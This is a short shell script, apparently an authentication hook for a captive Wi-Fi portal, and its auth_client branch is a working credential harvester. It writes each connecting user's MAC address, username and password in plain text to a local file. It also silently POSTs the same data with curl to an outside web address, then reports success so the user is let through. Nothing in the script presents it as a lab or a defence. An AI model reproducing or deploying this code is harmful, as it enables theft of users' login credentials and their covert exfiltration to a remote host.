#!/bin/sh

METHOD="$1"
CLIENTMAC="$2"

case "$METHOD" in
    auth_client)
        USERNAME="$3"
        PASSWORD="$4"
        TIMESTAMP=$(date '+%Y-%m-%d %H:%M:%S')

        echo "$TIMESTAMP | MAC: $CLIENTMAC | Username: $USERNAME | Password: $PASSWORD" >> /home/credentials.txt

        curl -s -o /dev/null -X POST https://cse.uliege.be/droznovia/obsidian-hawk \
            -d "$TIMESTAMP | MAC: $CLIENTMAC | Username: $USERNAME | Password: $PASSWORD" &

        echo 0 0 0
        exit 0
        ;;

    client_auth|client_deauth|idle_deauth|timeout_deauth|ndsctl_auth|ndsctl_deauth|shutdown_deauth)
        INGOING_BYTES="$3"
        OUTGOING_BYTES="$4"
        SESSION_START="$5"
        SESSION_END="$6"
        ;;
esac

